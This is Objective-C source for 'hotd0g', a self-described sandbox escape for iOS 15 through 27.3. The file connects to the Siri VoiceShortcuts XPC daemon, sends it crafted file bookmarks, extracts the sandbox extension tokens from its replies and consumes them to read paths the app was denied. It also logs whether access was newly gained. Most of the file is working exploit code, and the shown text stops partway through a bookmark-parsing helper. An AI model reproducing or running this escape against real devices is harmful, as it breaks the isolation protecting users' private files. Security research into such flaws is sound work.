//
//  Hotd0gShim.m
//  hotd0g
//
//  Created by Simon Münch on 7/24/26.
//

/*
     hotd0g - A sandbox escape for iOS 15.0 - 27.3 (RC).
     Copyright (C) 2026 Simon Münch (lostfnm)

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     You should have received a copy of the GNU General Public License
     along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

#import "Hotd0gShim.h"
#import <FileProvider/FileProvider.h>
#import <dlfcn.h>
#import <dirent.h>
#import <sys/stat.h>
#import <unistd.h>
#import <errno.h>
#import <fcntl.h>
#import <string.h>
#import <sys/utsname.h>
#import <sys/sysctl.h>
#import <stdatomic.h>

extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

@class FPSandboxingURLWrapper;

/// resolveBookmarkData: replies with THREE args (wrapper, bookmark, error). Matching the
/// exact signature matters — a bare (id) reply yields a misleading 4097/INTERRUPTED error.
@protocol HDVoiceShortcuts <NSObject>
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error))completion;
@end

@protocol HDFileProviderDaemon <NSObject>
- (void)getDomainsForProviderIdentifier:(NSString *)provider
                      completionHandler:(void (^)(NSString *providerIdentifier, NSArray *domains, NSError *error))completion;
- (void)addDomain:(id)domain forProviderIdentifier:(NSString *)provider
        byImportingDirectoryAtURL:(NSURL *)url nonWrappedURL:(NSURL *)nonWrappedURL
        userAllowedDBDrop:(BOOL)allowed knownFolders:(NSArray *)knownFolders
        completionHandler:(void (^)(NSString *domainIdentifier, NSError *error))completion;
- (void)removeDomain:(id)domain completionHandler:(void (^)(NSError *error))completion;
- (void)extendSandboxForFileURL:(NSURL *)url fromProviderID:(NSString *)provider
    toConsumerID:(NSString *)consumer completionHandler:(void (^)(FPSandboxingURLWrapper *wrapper, NSError *error))completion;
- (void)extendBookmarkForFileURL:(NSURL *)url toConsumerID:(NSString *)consumer
    options:(NSUInteger)options completionHandler:(void (^)(NSData *bookmark, NSError *error))completion;
- (void)extendBookmarkForItemID:(id)itemID consumerID:(NSString *)consumer
    completionHandler:(void (^)(NSString *bookmarkableString, NSError *error))completion;
- (void)documentURLFromItemID:(id)itemID creatingPlaceholderIfMissing:(BOOL)create
    ignoreAlternateContentsURL:(BOOL)ignore
    completionHandler:(void (^)(FPSandboxingURLWrapper *wrapper, FPSandboxingURLWrapper *alternate, NSError *error))completion;
@end

#pragma mark - logging

static void (^gLog)(NSString *) = nil;
static id gConn = nil;
static id<HDVoiceShortcuts> gProxy = nil;
static BOOL gConnectVerified = NO;
static NSData *gCarrierBookmark = nil;
static NSData *gAutomaticCarrierBookmark = nil;
static NSString *gAutomaticCarrierBlob = nil;
static NSString *gAutomaticCarrierDomain = nil;
static NSTimeInterval gAutomaticCarrierNextRetry = 0;
static NSDictionary<NSString *, NSNumber *> *gInoOf = nil;
static NSTimeInterval gInoMapNextRetry = 0;


// The shared XPC proxy has one recursive lock because several Vehicle features
// can request grants concurrently. Local filesystem reads run outside this lock;
// only grant/connection work is serialized. Recursive locking is needed because
// grant_path/fid_grant can call connect and reuse the same transport lock.
static NSRecursiveLock *HDTransportLock(void) {
    static NSRecursiveLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSRecursiveLock new]; });
    return lock;
}

static NSLock *CarrierBookmarkLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static NSLock *AutomaticCarrierBookmarkLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static NSLock *InoMapLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

void hd_set_carrier_bookmark(NSData *bookmark) {
    NSLock *lock = CarrierBookmarkLock();
    [lock lock];
    gCarrierBookmark = [bookmark copy];
    [lock unlock];
}
static _Atomic(unsigned int) gLogSuppressionCount = 0;

void hd_set_logger(void (^log)(NSString *line)) { gLog = [log copy]; }
void hd_set_log_suppressed(BOOL suppressed) {
    if (suppressed) {
        atomic_fetch_add_explicit(&gLogSuppressionCount, 1, memory_order_relaxed);
        return;
    }
    unsigned int current = atomic_load_explicit(&gLogSuppressionCount, memory_order_relaxed);
    while (current > 0 && !atomic_compare_exchange_weak_explicit(
        &gLogSuppressionCount, &current, current - 1,
        memory_order_relaxed, memory_order_relaxed)) {}
}

static void L(NSString *fmt, ...) {
    if (atomic_load_explicit(&gLogSuppressionCount, memory_order_relaxed) > 0) return;
    va_list ap; va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    fprintf(stdout, "(hd) %s\n", line.UTF8String ?: "(null)");
    fflush(stdout);
    NSLog(@"(hd) %@", line);
    if (gLog) gLog(line);
}

// Bookmark lifecycle failures remain visible even while a caller suppresses
// verbose Hotd0g transport diagnostics for a bulk read.
static void HDBookmarkLog(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *detail = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSString *line = [NSString stringWithFormat:@"bookmark: %@", detail ?: @"(null)"];
    fprintf(stdout, "(hd) %s\n", line.UTF8String ?: "(null)");
    fflush(stdout);
    NSLog(@"(hd) %@", line);
    if (gLog) gLog(line);
}

static NSString *NormalizedPrivatePath(NSString *path) {
    return [path hasPrefix:@"/var/"] ? [@"/private" stringByAppendingString:path] : (path ?: @"");
}

#pragma mark - read-only filesystem primitives

static NSString *ModeString(mode_t m) {
    char s[11];
    switch (m & S_IFMT) {
        case S_IFDIR:  s[0] = 'd'; break;
        case S_IFLNK:  s[0] = 'l'; break;
        case S_IFREG:  s[0] = '-'; break;
        case S_IFSOCK: s[0] = 's'; break;
        case S_IFIFO:  s[0] = 'p'; break;
        case S_IFCHR:  s[0] = 'c'; break;
        case S_IFBLK:  s[0] = 'b'; break;
        default:       s[0] = '?'; break;
    }
    const char *rwx = "rwxrwxrwx";
    for (int i = 0; i < 9; i++) s[i + 1] = (m & (1 << (8 - i))) ? rwx[i] : '-';
    if (m & S_ISUID) s[3] = (m & S_IXUSR) ? 's' : 'S';
    if (m & S_ISGID) s[6] = (m & S_IXGRP) ? 's' : 'S';
    if (m & S_ISVTX) s[9] = (m & S_IXOTH) ? 't' : 'T';
    s[10] = 0;
    return @(s);
}

/// Counts entries without keeping them. -1 means opendir failed; errno is left set.
static int CountEntries(const char *p) {
    DIR *d = opendir(p);
    if (!d) return -1;
    int n = 0;
    struct dirent *e;
    while ((e = readdir(d))) {
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        n++;
    }
    closedir(d);
    return n;
}

/// Used by hd_status; `count` adds the opendir walk.
static NSDictionary *StatusCommon(NSString *path, BOOL count) {
    const char *p = path.fileSystemRepresentation;
    if (!p) return @{ @"exists": @NO, @"errnoValue": @(EINVAL), @"isDir": @NO,
                      @"readable": @NO, @"writable": @NO, @"listable": @NO,
                      @"entryCount": @(-1) };
    struct stat st;
    BOOL exists = (lstat(p, &st) == 0);
    int le = exists ? 0 : errno;
    BOOL isDir = NO;
    if (exists) {
        isDir = S_ISDIR(st.st_mode);
        if (S_ISLNK(st.st_mode)) {
            struct stat ts;
            if (stat(p, &ts) == 0) isDir = S_ISDIR(ts.st_mode);
        }
    }
    BOOL readable = (access(p, R_OK) == 0);
    BOOL writable = (access(p, W_OK) == 0);   // permission query only; writes nothing
    int n = count && isDir ? CountEntries(p) : -1;
    return @{ @"exists": @(exists), @"errnoValue": @(le), @"isDir": @(isDir),
              @"readable": @(readable), @"writable": @(writable),
              @"listable": @(count ? (n >= 0) : (readable && isDir)),
              @"entryCount": @(n),
              @"size": @(exists ? (unsigned long long)st.st_size : 0),
              @"modeString": exists ? ModeString(st.st_mode) : @"?????????",
              @"uid": @(exists ? st.st_uid : 0),
              @"gid": @(exists ? st.st_gid : 0),
              @"mtime": @(exists ? (double)st.st_mtimespec.tv_sec : 0) };
}

NSDictionary *hd_status(NSString *path) { return StatusCommon(path, YES); }

NSDictionary *hd_list(NSString *path) {
    const char *p = path.fileSystemRepresentation;
    DIR *d = p ? opendir(p) : NULL;
    if (!d) {
        int e = p ? errno : EINVAL;
        return @{ @"ok": @NO, @"errnoValue": @(e), @"entries": @[] };
    }
    NSMutableArray *out = [NSMutableArray array];
    struct dirent *e;
    int readError = 0;
    NSUInteger skippedNames = 0;
    for (;;) {
        errno = 0;
        e = readdir(d);
        if (!e) {
            readError = errno;
            break;
        }
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        NSString *name = @(e->d_name);
        if (!name) {
            skippedNames++;
            continue;
        }
        NSString *full = [path isEqualToString:@"/"]
            ? [@"/" stringByAppendingString:name]
            : [path stringByAppendingPathComponent:name];
        const char *fp = full.fileSystemRepresentation;

        struct stat st;
        BOOL haveStat = (fp && lstat(fp, &st) == 0);
        BOOL isLink = haveStat && S_ISLNK(st.st_mode);
        BOOL isDir  = haveStat && S_ISDIR(st.st_mode);
        NSString *linkTarget = nil;
        BOOL linkIsDir = NO;
        if (isLink) {
            char buf[PATH_MAX];
            ssize_t n = readlink(fp, buf, sizeof(buf) - 1);
            if (n > 0) { buf[n] = 0; linkTarget = @(buf); }
            struct stat ts;
            if (stat(fp, &ts) == 0) linkIsDir = S_ISDIR(ts.st_mode);
        }
        [out addObject:@{
            @"name": name,
            @"path": full,
            @"isDir": @(isDir),
            @"isLink": @(isLink),
            @"linkTarget": linkTarget ?: @"",
            @"linkIsDir": @(linkIsDir),
            @"size": @(haveStat ? (unsigned long long)st.st_size : 0),
            @"mode": @(haveStat ? st.st_mode : 0),
            @"modeString": haveStat ? ModeString(st.st_mode) : @"?????????",
            @"uid": @(haveStat ? st.st_uid : 0),
            @"gid": @(haveStat ? st.st_gid : 0),
            @"mtime": @(haveStat ? (double)st.st_mtimespec.tv_sec : 0),
            @"readable": @(fp && access(fp, R_OK) == 0),
            @"writable": @(fp && access(fp, W_OK) == 0),
            @"statted": @(haveStat),
        }];
    }
    closedir(d);
    if (readError)
        return @{ @"ok": @NO, @"complete": @NO, @"errnoValue": @(readError),
                  @"skippedNames": @(skippedNames), @"entries": out };
    [out sortUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
        BOOL da = [a[@"isDir"] boolValue] || [a[@"linkIsDir"] boolValue];
        BOOL db = [b[@"isDir"] boolValue] || [b[@"linkIsDir"] boolValue];
        if (da != db) return da ? NSOrderedAscending : NSOrderedDescending;
        return [a[@"name"] localizedStandardCompare:b[@"name"]];
    }];
    return @{ @"ok": @YES, @"complete": @(skippedNames == 0),
              @"skippedNames": @(skippedNames), @"errnoValue": @0, @"entries": out };
}

NSDictionary *hd_read(NSString *path, unsigned long long offset, unsigned long long maxBytes) {
    const char *p = path.fileSystemRepresentation;
    int fd = p ? open(p, O_RDONLY) : -1;
    if (fd < 0) return @{ @"ok": @NO, @"errnoValue": @(p ? errno : EINVAL), @"size": @0 };
    struct stat st;
    unsigned long long size = (fstat(fd, &st) == 0) ? (unsigned long long)st.st_size : 0;
    if (offset && lseek(fd, (off_t)offset, SEEK_SET) < 0) {
        int e = errno; close(fd);
        return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) };
    }
    NSMutableData *buf = [NSMutableData dataWithLength:(NSUInteger)maxBytes];
    ssize_t got = read(fd, buf.mutableBytes, (size_t)maxBytes);
    int e = (got < 0) ? errno : 0;
    close(fd);
    if (got < 0) return @{ @"ok": @NO, @"errnoValue": @(e), @"size": @(size) };
    [buf setLength:(NSUInteger)got];
    return @{ @"ok": @YES, @"errnoValue": @0, @"size": @(size), @"data": buf };
}

#pragma mark - the bug

static NSString *TokenPreview(NSData *token) {
    NSMutableString *s = [NSMutableString string];
    const unsigned char *b = token.bytes;
    for (NSUInteger i = 0; i < MIN(token.length, (NSUInteger)320); i++) {
        if (b[i] >= 0x20 && b[i] < 0x7f) [s appendFormat:@"%c", b[i]];
        else [s appendFormat:@"\\x%02x", b[i]];
    }
    return s;
}

/// Reads the issued extension class straight out of the token. read-write is
/// checked FIRST because "read" is a prefix of "read-write".
static NSString *TokenClass(NSData *token) {
    NSString *s = [[NSString alloc] initWithData:token encoding:NSASCIIStringEncoding];
    if (!s) {
        NSMutableString *m = [NSMutableString string];
        const unsigned char *b = token.bytes;
        for (NSUInteger i = 0; i < token.length; i++)
            [m appendFormat:@"%c", (b[i] >= 0x20 && b[i] < 0x7f) ? b[i] : '.'];
        s = m;
    }
    if ([s containsString:@"com.apple.app-sandbox.read-write"]) return @"read-write";
    if ([s containsString:@"com.apple.app-sandbox.read"])       return @"read";
    if ([s containsString:@"com.apple.security.exception"])      return @"exception";
    return @"unknown";
}

static void LoadFrameworks(void) {
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (int i = 0; i < 5; i++) {
        void *h = dlopen(paths[i], RTLD_NOW);
        L(@"dlopen %s -> %s", strrchr(paths[i], '/') + 1, h ? "ok" : dlerror());
    }
}

static NSLock *ConnectLock(void) {
    static NSLock *l;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ l = [NSLock new]; });
    return l;
}

static NSLock *ConnectAttemptLock(void) {
    static NSLock *l;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ l = [NSLock new]; });
    return l;
}

static void ClearConnectionIfCurrent(id connection) {
    if (!connection) return;
    NSLock *lock = ConnectLock();
    [lock lock];
    if (gConn == connection) {
        gProxy = nil;
        gConn = nil;
        gConnectVerified = NO;
    }
    [lock unlock];
}

static NSDictionary *hd_connect_internal(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    NSLock *lock = ConnectLock();
    [lock lock];

    if (gProxy && gConn && gConnectVerified) {
        [lock unlock];
        L(@"hd_connect: reusing the verified connection");
        return @{ @"ok": @YES, @"protocolReal": @(NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface") != nil),
                  @"control": @"verified", @"shortcutCount": @(-1) };
    }

    // An unverified proxy is never reusable. This covers a previous probe that
    // timed out before an interruption callback was delivered, and prevents the
    // stale-proxy loop seen as repeated 4097 / NO REPLY events.
    id staleConnection = nil;
    if ((gConn || gProxy) && (!gConn || !gProxy || !gConnectVerified)) {
        staleConnection = gConn;
        gConn = nil;
        gProxy = nil;
        gConnectVerified = NO;
    }

    id connection = gConn;
    id<HDVoiceShortcuts> proxy = gProxy;
    Protocol *real = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");

    if (!connection || !proxy) {
        LoadFrameworks();
        Class connCls = NSClassFromString(@"NSXPCConnection");
        if (!connCls) {
            [lock unlock];
            if (staleConnection) [staleConnection invalidate];
            return @{ @"ok": @NO, @"error": @"NSXPCConnection absent" };
        }

        connection = [[connCls alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:")
                                           withObject:@"com.apple.siri.VoiceShortcuts.xpc"
                                           withObject:nil];
        if (!connection) {
            [lock unlock];
            if (staleConnection) [staleConnection invalidate];
            return @{ @"ok": @NO, @"error": @"could not create NSXPCConnection" };
        }
        gConn = connection;
        gConnectVerified = NO;

        // Use the daemon's real protocol where available. The probe below calls
        // resolveBookmarkData with an empty bookmark: this is read-only and asks
        // only whether the actual grant endpoint responds; it does not request
        // access to a filesystem path or create a security extension.
        NSXPCInterface *iface = real
            ? [NSXPCInterface interfaceWithProtocol:real]
            : [NSXPCInterface interfaceWithProtocol:@protocol(HDVoiceShortcuts)];
        [connection setRemoteObjectInterface:iface];

        __weak id weakConnection = connection;
        [connection setInterruptionHandler:^{
            id current = weakConnection;
            ClearConnectionIfCurrent(current);
            L(@"!! INTERRUPTED");
        }];
        [connection setInvalidationHandler:^{
            id current = weakConnection;
            ClearConnectionIfCurrent(current);
            L(@"!! INVALIDATED");
        }];
        [connection resume];
        L(@"xpc_connect com.apple.siri.VoiceShortcuts.xpc -> resumed");

        gProxy = [connection remoteObjectProxyWithErrorHandler:^(NSError *error) {
            id current = weakConnection;
            ClearConnectionIfCurrent(current);
            L(@"proxy error: %@ %ld %@", error.domain, (long)error.code, error.localizedDescription);
        }];
        proxy = gProxy;
    }

    [lock unlock];
    // Invalidate after releasing ConnectLock: the invalidation handler also
    // takes that lock, and its identity check must not affect the new proxy.
    if (staleConnection) [staleConnection invalidate];

    if (!connection || !proxy) {
        return @{ @"ok": @NO, @"error": @"could not create the XPC proxy" };
    }

    // getVoiceShortcuts is entitlement-gated and can remain unanswered for
    // eight seconds on normal devices. It is not a Hotd0g capability check.
    // Instead, issue a tiny invalid-bookmark request to the actual
    // resolveBookmarkData endpoint and allow a short startup grace period.
    dispatch_semaphore_t semaphore = dispatch_semaphore_create(0);
    [proxy resolveBookmarkData:[NSData data]
                    completion:^(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error) {
        (void)wrapper;
        (void)bookmark;
        (void)error;
        dispatch_semaphore_signal(semaphore);
    }];

    BOOL timedOut = dispatch_semaphore_wait(
        semaphore,
        dispatch_time(DISPATCH_TIME_NOW, 3 * NSEC_PER_SEC)
    ) != 0;
    if (timedOut) {
        ClearConnectionIfCurrent(connection);
        [connection invalidate];
        L(@"connection probe -> no reply within 3s");
        return @{ @"ok": @NO, @"protocolReal": @(real != nil),
                  @"control": @"resolveBookmarkData timeout", @"error": @"Hotd0g XPC endpoint did not reply within 3s" };
    }

    BOOL stillCurrent = NO;
    [lock lock];
    if (gConn == connection && gProxy == proxy) {
        gConnectVerified = YES;
        stillCurrent = YES;
    }
    [lock unlock];

    // A daemon interruption can race with the reply callback. Do not report a
    // successful launch probe when the connection was invalidated meanwhile.
    if (!stillCurrent) {
        [connection invalidate];
        return @{ @"ok": @NO, @"protocolReal": @(real != nil),
                  @"control": @"connection interrupted during probe",
                  @"error": @"Hotd0g XPC connection was interrupted during verification" };
    }

    return @{ @"ok": @YES, @"protocolReal": @(real != nil),
              @"control": @"resolveBookmarkData replied", @"shortcutCount": @(-1) };
}

static id<HDVoiceShortcuts> VerifiedProxy(void) {
    NSLock *lock = ConnectLock();
    [lock lock];
    id<HDVoiceShortcuts> proxy = (gConn && gProxy && gConnectVerified) ? gProxy : nil;
    [lock unlock];
    return proxy;
}

NSDictionary *hd_probe_connection(void) {
    // Launch-only health check: use a temporary, minimal XPC connection and
    // the exact three-argument resolveBookmarkData reply signature. Load only
    // FileProvider (the wrapper's defining framework); skip the private
    // shortcut/workflow frameworks, inode scans and shared Hotd0g state.
    dlopen("/System/Library/Frameworks/FileProvider.framework/FileProvider", RTLD_NOW | RTLD_LOCAL);
    Class connectionClass = NSClassFromString(@"NSXPCConnection");
    if (!connectionClass) {
        return @{ @"ok": @NO, @"error": @"NSXPCConnection absent" };
    }

    id connection = [[connectionClass alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:")
                                                  withObject:@"com.apple.siri.VoiceShortcuts.xpc"
                                                  withObject:nil];
    if (!connection) {
        return @{ @"ok": @NO, @"error": @"could not create temporary XPC connection" };
    }

    NSXPCInterface *interface = [NSXPCInterface interfaceWithProtocol:@protocol(HDVoiceShortcuts)];
    [connection setRemoteObjectInterface:interface];
    [connection resume];

    dispatch_semaphore_t semaphore = dispatch_semaphore_create(0);
    __block BOOL receivedReply = NO;
    __block NSString *proxyError = nil;
    id<HDVoiceShortcuts> proxy = [connection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        proxyError = [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
        dispatch_semaphore_signal(semaphore);
    }];

    [proxy resolveBookmarkData:[NSData data]
                    completion:^(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error) {
        (void)wrapper;
        (void)bookmark;
        (void)error; // An expected invalid-bookmark error still proves the endpoint replied.
        receivedReply = YES;
        dispatch_semaphore_signal(semaphore);
    }];

    BOOL timedOut = dispatch_semaphore_wait(
        semaphore,
        dispatch_time(DISPATCH_TIME_NOW, 3 * NSEC_PER_SEC)
    ) != 0;
    [connection invalidate];

    if (receivedReply) return @{ @"ok": @YES, @"control": @"endpoint replied" };
    return @{ @"ok": @NO,
              @"error": timedOut ? @"Hotd0g endpoint did not reply within 3s"
                                  : (proxyError ?: @"Hotd0g XPC proxy returned an error") };
}

NSDictionary *hd_connect(void) {
    NSRecursiveLock *transportLock = HDTransportLock();
    [transportLock lock];
    @try {

    // Only one caller may create/probe the global XPC proxy at a time. The
    // connection lock itself is released while awaiting the daemon callback,
    // so interruption handlers remain free to invalidate it.
    NSLock *attemptLock = ConnectAttemptLock();
    [attemptLock lock];
    NSDictionary *result = nil;
    @try {
        result = hd_connect_internal();
    } @finally {
        [attemptLock unlock];
    }
    return result ?: @{ @"ok": @NO, @"error": @"connection probe returned no result" };

    } @finally {
        [transportLock unlock];
    }
}

NSDictionary *hd_grant(NSString *path) {
    NSRecursiveLock *transportLock = HDTransportLock();
    [transportLock lock];
    @try {

    id<HDVoiceShortcuts> proxy = VerifiedProxy();
    if (!proxy) {
        NSDictionary *c = hd_connect();
        if (![c[@"ok"] boolValue] || !(proxy = VerifiedProxy()))
            return @{ @"ok": @NO, @"stage": @"connect", @"tokenClass": @"none",
                      @"tokenBytes": @0, @"handle": @(-1),
                      @"error": c[@"error"] ?: @"connect failed" };
    }

    NSDictionary *before = hd_status(path);
    L(@"grant %@", path);
    L(@"  BEFORE exists=%@ readable=%@ writable=%@ listable=%@ entries=%@ errno=%@",
      before[@"exists"], before[@"readable"], before[@"writable"],
      before[@"listable"], before[@"entryCount"], before[@"errnoValue"]);

    // bookmarkDataWithOptions: fails (NSCocoaError 260) for a path that cannot be
    // lstat'd, so such a path cannot be probed this way at all. errno=2 in the
    // pre-state means UNTESTED, not denied.
    if (![before[@"exists"] boolValue]) {
        L(@"  cannot lstat (errno=%@) -> UNTESTED, bookmark cannot be built", before[@"errnoValue"]);
        return @{ @"ok": @NO, @"stage": @"lstat", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before, @"after": before,
                  @"error": [NSString stringWithFormat:@"lstat failed, errno=%@ — UNTESTED, not denied",
                             before[@"errnoValue"]] };
    }

    NSError *bmErr = nil;
    NSURL *target = [NSURL fileURLWithPath:path];
    NSData *bm = [target bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil
                                   relativeToURL:nil error:&bmErr];
    if (!bm.length) {
        L(@"  bookmarkDataWithOptions failed: %@ %ld", bmErr.domain, (long)bmErr.code);
        return @{ @"ok": @NO, @"stage": @"bookmark", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before, @"after": before,
                  @"error": [NSString stringWithFormat:@"%@ %ld — UNTESTED, not denied",
                             bmErr.domain, (long)bmErr.code] };
    }
    L(@"  bookmark built: %lu B", (unsigned long)bm.length);

    __block NSData *scope = nil;
    __block NSString *resolved = nil;
    __block NSString *xerr = nil;
    __block NSString *wrapperClass = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [proxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *bookmark, NSError *error) {
        id wo = (id)w;
        if (wo) {
            wrapperClass = NSStringFromClass([wo class]);
            @try {
                scope = [wo valueForKey:@"scope"];
                resolved = [[wo valueForKey:@"url"] path];
            } @catch (NSException *ex) {
                xerr = [NSString stringWithFormat:@"KVC on wrapper: %@", ex.reason];
            }
        }
        if (error) xerr = [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC)) != 0) {
        L(@"  resolveBookmarkData -> NO REPLY within 8s");
        return @{ @"ok": @NO, @"stage": @"timeout", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before, @"after": before,
                  @"error": @"no reply within 8s" };
    }
    L(@"  resolveBookmarkData -> wrapper=%@ url=%@ scope=%luB error=%@",
      wrapperClass ?: @"nil", resolved ?: @"nil", (unsigned long)scope.length, xerr ?: @"none");

    if (!scope.length) {
        // Only NSPOSIXErrorDomain 1 back from the daemon is a real denial.
        return @{ @"ok": @NO, @"stage": @"no-token", @"tokenClass": @"none",
                  @"tokenBytes": @0, @"handle": @(-1), @"before": before,
                  @"after": hd_status(path),
                  @"resolvedPath": resolved ?: @"",
                  @"error": xerr ?: @"no scope token in reply" };
    }

    NSString *cls = TokenClass(scope);
    NSMutableData *z = [scope mutableCopy];
    char nul = 0;
    [z appendBytes:&nul length:1];
    int64_t handle = sandbox_extension_consume((const char *)z.bytes);
    L(@"  token class=%@ (%lu B), sandbox_extension_consume -> %lld", cls, (unsigned long)scope.length, handle);

    NSDictionary *after = hd_status(path);
    L(@"  AFTER  readable=%@ writable=%@ listable=%@ entries=%@",
      after[@"readable"], after[@"writable"], after[@"listable"], after[@"entryCount"]);

    BOOL gainedRead = (![before[@"listable"] boolValue] && [after[@"listable"] boolValue]) ||
                      (![before[@"readable"] boolValue] && [after[@"readable"] boolValue]);
    L(@"  >>> %@", gainedRead ? @"NEW ACCESS (was denied before the grant)"
                              : @"already accessible before the grant — not a new win");

    return @{ @"ok": @(handle > 0 || [after[@"listable"] boolValue] || [after[@"readable"] boolValue]),
              @"stage": @"done",
              @"resolvedPath": resolved ?: path,
              @"tokenClass": cls,
              @"tokenBytes": @(scope.length),
              @"handle": @(handle),
              @"gainedAccess": @(gainedRead),
              @"tokenPreview": TokenPreview(scope),
              @"before": before,
              @"after": after };

    } @finally {
        [transportLock unlock];
    }
}




NSDictionary *hd_identity(void) {
    struct utsname u;
    uname(&u);
    NSOperatingSystemVersion v = [NSProcessInfo processInfo].operatingSystemVersion;
    NSString *build = @"";
    size_t len = 0;
    if (sysctlbyname("kern.osversion", NULL, &len, NULL, 0) == 0 && len) {
        char *b = malloc(len);
        if (b && sysctlbyname("kern.osversion", b, &len, NULL, 0) == 0) build = @(b);
        free(b);
    }
    return @{
        @"machine": @(u.machine),
        @"os": [NSString stringWithFormat:@"%ld.%ld.%ld", (long)v.majorVersion,
                (long)v.minorVersion, (long)v.patchVersion],
        @"build": build,
        @"bundleID": [NSBundle mainBundle].bundleIdentifier ?: @"",
        @"pid": @(getpid()),
        @"uid": @(getuid()),
    };
}

#pragma mark - synchronous bookmark resolution


/// One synchronous resolveBookmarkData: round trip against the live proxy.
static BOOL ResolveOnceTimeoutOnProxy(id proxy, NSData *bm, NSString **outURL, NSData **outScope,
                                       NSString **outErr, NSTimeInterval timeout) {
    if (!proxy) { if (outErr) *outErr = @"no proxy"; return NO; }
    __block NSString *url = nil, *err = nil;
    __block NSData *scope = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [proxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *b, NSError *e) {
        id wo = (id)w;
        if (wo) {
            @try {
                scope = [wo valueForKey:@"scope"];
                url = [[wo valueForKey:@"url"] path];
            } @catch (NSException *ex) { err = ex.reason; }
        }
        if (e) err = [NSString stringWithFormat:@"%@ %ld %@", e.domain, (long)e.code,
                      e.localizedDescription ?: @""];
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(timeout * NSEC_PER_SEC))) != 0) {
        if (outErr) *outErr = [NSString stringWithFormat:@"no reply within %.2fs", timeout];
        return NO;
    }
    if (outURL) *outURL = url;
    if (outScope) *outScope = scope;
    if (outErr) *outErr = err;
    return scope.length > 0;
}

static BOOL ResolveOnceTimeout(NSData *bm, NSString **outURL, NSData **outScope,
                               NSString **outErr, NSTimeInterval timeout) {
    return ResolveOnceTimeoutOnProxy(gProxy, bm, outURL, outScope, outErr, timeout);
}

static int64_t ConsumeScope(NSData *scope) {
    if (!scope.length) return -1;
    NSMutableData *z = [scope mutableCopy];
    char nul = 0; [z appendBytes:&nul length:1];
    return sandbox_extension_consume((const char *)z.bytes);
}

static NSData *BookmarkFor(NSString *path, NSString **outErr) {
    NSError *e = nil;
    NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                       includingResourceValuesForKeys:nil
                                                        relativeToURL:nil error:&e];
    if (!bm.length && outErr)
        *outErr = [NSString stringWithFormat:@"%@ %ld", e.domain, (long)e.code];
    return bm;
}

#pragma mark - bookmark blob structure

static uint32_t BMRead32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

#pragma mark - bookmark record lookup

/// Record offset for a TOC key, or UINT32_MAX. Walks the whole TOC chain.
static uint32_t BMKeyOffset(NSData *bm, NSUInteger hdr, uint32_t key) {
    BOOL ok = YES;
    uint32_t tocOff = BMRead32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next  = BMRead32(bm, t + 12, &ok);
        uint32_t count = BMRead32(bm, t + 16, &ok);
